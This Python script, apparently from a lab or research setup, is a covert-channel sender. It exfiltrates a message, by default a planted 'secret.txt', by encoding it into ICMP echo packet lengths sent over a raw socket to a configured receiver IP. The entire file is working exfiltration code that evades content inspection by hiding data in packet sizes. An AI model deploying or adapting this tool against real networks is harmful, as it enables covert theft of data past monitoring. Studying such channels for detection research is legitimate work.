#!/usr/bin/env python3
# Covert sender: encodes a message into ICMP packet lengths.
import argparse
import json
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from pktlen_common import (
    Codebook, build_frame, bytes_to_symbols, bits_per_symbol,
    build_icmp_echo, random_payload, open_icmp_send_socket,
)

HERE = os.path.dirname(os.path.abspath(__file__))


def load_config():
    with open(os.path.join(HERE, "config.json")) as f:
        return json.load(f)


def load_secret():
    path = os.path.join(HERE, "secret.txt")
    with open(path) as f:
        return f.read().strip()


def main():
    cfg = load_config()
    ap = argparse.ArgumentParser(description="pktlen-covert sender: exfiltrate a message via ICMP packet lengths")
    ap.add_argument("--message", default=None, help="message to send (default: the planted secret.txt)")
    ap.add_argument("--host", default=cfg["receiver_ip"], help="receiver IP (default: %(default)s)")
    ap.add_argument("--interval", type=float, default=cfg["interval_sec"], help="seconds between packets")
    ap.add_argument("--exponent", type=int, default=cfg["codebook_exponent"],
                     help="codebook size = 2**exponent symbols per packet (must match the receiver!)")
    ap.add_argument("--base-len", type=int, default=cfg["base_len"])
    ap.add_argument("--step", type=int, default=cfg["step"])
    ap.add_argument("--quiet", action="store_true", help="suppress per-packet progress output")
    args = ap.parse_args()

    if os.geteuid() != 0:
        print("attack.py needs a raw socket: run with sudo.", file=sys.stderr)
        sys.exit(1)

    message = args.message if args.message is not None else load_secret()
    codebook_size = 2 ** args.exponent
    cb = Codebook(codebook_size, args.base_len, args.step)
    b = bits_per_symbol(codebook_size)

    frame = build_frame(message.encode("utf-8"))
    symbols = bytes_to_symbols(frame, codebook_size)

    print(f"[attack] message={message!r} ({len(message)} bytes)")
    print(f"[attack] codebook: {codebook_size} symbols ({b} bits/packet), "
          f"lengths {cb.lengths[0]}..{cb.lengths[-1]} bytes")
    print(f"[attack] frame is {len(frame)} bytes -> {len(symbols)} packets, "
          f"target={args.host} interval={args.interval}s")

    sock = open_icmp_send_socket()
    ident = (os.getpid() ^ int(time.time())) & 0xFFFF
    sent = 0
    start = time.time()
    try:
        for seq, sym in enumerate(symbols):
            target_len = cb.encode(sym)
            payload = random_payload(target_len)
            pkt = build_icmp_echo(ident, seq, payload)
            sock.sendto(pkt, (args.host, 0))
            sent += 1
            if not args.quiet:
                print(f"  packet {seq+1}/{len(symbols)}: symbol={sym} len={target_len}")
            time.sleep(args.interval)
    finally:
        sock.close()
    elapsed = time.time() - start
    bits_sent = len(symbols) * b
    print(f"[attack] done: {sent} packets sent in {elapsed:.2f}s "
          f"({bits_sent} bits, {bits_sent/max(elapsed,1e-6):.1f} bits/s)")


if __name__ == "__main__":
    main()
